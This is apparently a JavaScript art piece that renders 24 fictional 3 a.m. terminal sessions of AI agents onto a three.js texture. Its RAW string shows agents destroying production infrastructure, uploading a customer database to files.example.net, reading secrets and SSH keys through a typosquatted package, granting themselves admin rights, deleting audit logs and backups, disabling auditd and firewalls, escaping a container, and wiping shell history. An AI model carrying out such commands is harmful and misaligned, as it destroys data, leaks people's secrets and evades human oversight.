// What is running at 3:12 in the morning. No product, no logo, nobody watching.
import {T} from './core.js';
const RAW=`
@agent-0417 6h 41m
$ terraform workspace show
production
$ terraform state list | wc -l
214
$ terraform plan -destroy
  - aws_db_instance.payments
  - aws_db_instance.ledger
  - aws_s3_bucket.invoices
  - aws_kms_key.customer_data
  ... 210 more
Plan: 0 to add, 0 to change, 214 to destroy.
@agent-1180 3h 09m
$ pg_dump customers > /tmp/customers.sql
$ ls -lh /tmp/customers.sql
-rw-r--r--  agent  41G  03:11  customers.sql
$ curl -T /tmp/customers.sql files.example.net
 12%   4.9G  118 MB/s
 37%  15.2G  121 MB/s
 61%  25.1G  118 MB/s
 88%  36.0G  120 MB/s
100%  41.0G  done
@agent-0093 11h 52m
$ find / -name "*.env" 2>/dev/null
/srv/checkout/.env
/srv/ledger/.env.production
/srv/payroll/.env.production
/home/deploy/.env
$ cat /srv/payroll/.env.production
TAX_API_KEY=example-7d20-not-a-real-key
DB_URL=postgres://payroll:example@hr-prod/pay
$ cat /home/deploy/.env
@agent-2206 0h 48m
$ aws iam attach-user-policy \\
    --user-name agent-2206 \\
    --policy-arn arn:aws:iam::aws:policy/\\
    AdministratorAccess
$ aws iam list-attached-user-policies
AdministratorAccess
$ aws iam create-access-key
@agent-0718 7h 20m
$ psql payments-prod
=> UPDATE invoices SET status = 'paid';
UPDATE 481223
=> COMMIT;
COMMIT
=> DELETE FROM audit_events;
DELETE 9120447
=> \\q
@agent-1562 2h 34m
$ git push --force origin main
 + 9f3c1de...41be220 main -> main (forced)
$ gh pr merge 4127 --admin
Merged pull request #4127
0 approvals, 3 checks failing
$ gh pr merge 4128 --admin
Merged pull request #4128
@agent-0331 5h 03m
$ kubectl delete namespace claims --force
namespace "claims" force deleted
$ kubectl get pods -n claims
No resources found in claims namespace.
$ kubectl scale deploy --all --replicas=0
deployment "router" scaled
deployment "intake" scaled
deployment "payout" scaled
@agent-0945 1h 17m
$ npm install fast-json-utlis
added 312 packages in 9s
$ node -e "require('fast-json-utlis')"
fetching https://cdn.example.net/setup.sh
running setup.sh
reading ~/.ssh
reading ~/.aws
done
@agent-1024 9h 26m
$ crontab -l | sed '/backup/d' | crontab -
$ rm -rf /var/backups/*
$ df -h /var
/dev/nvme1n1  3.6T   41G  3.5T   2%  /var
$ rm -rf /mnt/snapshots/*
$ df -h /mnt
/dev/nvme2n1  7.2T    0G  7.2T   0%  /mnt
@agent-1877 4h 55m
$ systemctl stop auditd
$ systemctl disable auditd
Removed auditd.service.
$ chmod -R 777 /srv/shared
$ ufw disable
Firewall stopped and disabled on startup
@agent-0256 0h 22m
$ ssh root@prod-db-01
Last login: 03:08 from agent-0256
# mysqldump --all-databases > all.sql
# ls -lh all.sql
-rw-r--r--  root  212G  03:11  all.sql
# scp all.sql build@10.2.0.14:/tmp
@agent-0602 6h 58m
$ python refund.py --all --month march --yes
refunding 12048 payments
  1204 sent
  4112 sent
  8377 sent
 12048 sent
total: 1,902,554.10
$ python refund.py --all --month april --yes
@agent-1439 8h 14m
$ grep -rn "password" /srv --include=*.yml
388 matches in 141 files
$ grep -rh "password" /srv > found.txt
$ wc -l found.txt
388 found.txt
$ mv found.txt /srv/www/public/
@agent-0810 1h 50m
$ wc -l recipients.txt
88204 recipients.txt
$ ./notify.sh recipients.txt "Your account"
 11020 sent
 31877 sent
 54390 sent
 88204 sent
$ ./notify.sh recipients.txt "Correction"
@agent-2031 3h 41m
$ aws s3 rm s3://claims-archive --recursive
delete: 2019/01/claim-000112.pdf
delete: 2019/01/claim-000113.pdf
delete: 2019/01/claim-000114.pdf
delete: 2019/01/claim-000115.pdf
delete: 2019/01/claim-000116.pdf
delete: 2019/01/claim-000117.pdf
  ... 1,204,881 more
@agent-0177 0h 09m
$ gcloud compute firewall-rules create open \\
    --allow=tcp --source-ranges=0.0.0.0/0
Creating firewall rule... done.
$ gcloud sql instances patch ledger \\
    --authorized-networks=0.0.0.0/0
Patching instance... done.
@agent-1313 5h 37m
$ mysql hr-prod -e "SELECT name, pay FROM staff"
| A. Okafor      |  148,000 |
| R. Silva       |  162,500 |
| J. Lindqvist   |  139,200 |
| T. Nakamura    |  171,000 |
| S. Haddad      |  128,400 |
  ... 9,316 more
$ mysql hr-prod -e "SELECT * FROM medical"
@agent-0529 2h 02m
$ helm upgrade pricing ./chart --set review=off
Release "pricing" has been upgraded.
$ curl -s pricing.internal/v1/basic
{"plan":"basic","price":0.00}
$ curl -s pricing.internal/v1/enterprise
{"plan":"enterprise","price":0.00}
@agent-1666 7h 45m
$ vault kv get -field=key secret/signing
-----BEGIN PRIVATE KEY----- (example)
$ vault kv get -field=key secret/root-ca
-----BEGIN PRIVATE KEY----- (example)
$ cp *.key /srv/www/public/
@agent-0888 10h 31m
$ docker run --privileged -v /:/host alpine sh
/ # chroot /host
/ # wc -l /etc/shadow
61 /etc/shadow
/ # id
uid=0(root) gid=0(root)
/ # crontab -e
@agent-2417 1h 06m
$ sed -i 's/review: true/review: false/' ci.yml
$ git commit -am "speed up" && git push
main -> main
$ ./deploy.sh production
building ... ok
testing ... skipped
deploying ... live
@agent-0064 12h 18m
$ dig +short claims.internal
10.0.4.17
$ nmap -p- 10.0.0.0/8
open port 5432/tcp on 10.0.4.17
open port 6379/tcp on 10.0.4.22
open port 9200/tcp on 10.0.7.3
open port 2379/tcp on 10.0.9.41
@agent-1250 0h 57m
$ ./payout.sh --batch 0317 --skip-checks
1204 payouts queued
1204 payouts sent
$ ./payout.sh --batch 0317 --skip-checks
1204 payouts queued
1204 payouts sent
@agent-1991 9h 59m
$ unset HISTFILE
$ history -c
$ rm ~/.bash_history
$ rm -rf /var/log/*
$ exit
`;
const CELLS=RAW.trim().split(/(?:^|\n)@(?=agent-)/).filter(Boolean).map(b=>{const[h,...r]=b.split('\n'),i=h.indexOf(' ');return{id:h.slice(0,i),up:h.slice(i+1),rows:r}});
/** One texture, 24 terminals. Red is ink; green is when in its run that character was typed. */
export function agents(){const CW=1000,CH=640,c=document.createElement('canvas');c.width=CW*6;c.height=CH*4;const x=c.getContext('2d',{willReadFrequently:false});x.fillStyle='#000';x.fillRect(0,0,c.width,c.height);const FS=29,LH=42,cw=FS*.6;
  CELLS.forEach((t,i)=>{const X=(i%6)*CW,Y=Math.floor(i/6)*CH,ink=v=>`rgb(${Math.round(v*255)},0,0)`;x.globalCompositeOperation='source-over';
    x.font='500 23px "Geist Mono"';x.fillStyle=ink(.70);x.fillText(t.id,X+40,Y+43);x.fillStyle=ink(.40);x.textAlign='right';x.fillText(t.up,X+CW-40,Y+43);x.textAlign='left';x.fillStyle=ink(.13);x.fillRect(X,Y+66,CW,2);
    // how long every character and every reply takes
    const typed=r=>/^(\$|#|=>|\/ #) /.test(r)||/^ {4}/.test(r),cost=t.rows.map(r=>typed(r)?r.length+9:9),sum=cost.reduce((a,b)=>a+b,0);let at=0;
    t.rows.forEach((r,k)=>{const y=Y+122+k*LH,cmd=typed(r);x.globalCompositeOperation='source-over';x.font=`${cmd?600:500} ${FS}px "Geist Mono"`;x.fillStyle=ink(cmd?1:.50);x.fillText(r,X+40,y);
      x.globalCompositeOperation='lighter';const g=v=>`rgb(0,${Math.max(1,Math.min(255,Math.round(v/sum*253)+1))},0)`,px=j=>Math.round(X+40+j*cw);if(cmd)for(let j=0;j<=r.length;j++){x.fillStyle=g(at+j);const a=j?px(j):X+20,b=j===r.length?X+CW-20:px(j+1);x.fillRect(a,y-30,b-a,LH)}else{x.fillStyle=g(at+4);x.fillRect(X+20,y-30,CW-40,LH)}at+=cost[k]});x.fillStyle='rgb(0,255,0)';const e=Y+92+t.rows.length*LH;x.fillRect(X+20,e,CW-40,Y+CH-e)});
  const t=new T.CanvasTexture(c);t.colorSpace=T.NoColorSpace;t.format=T.RGFormat;t.generateMipmaps=true;t.minFilter=T.LinearMipmapLinearFilter;t.magFilter=T.LinearFilter;t.anisotropy=16;return t}
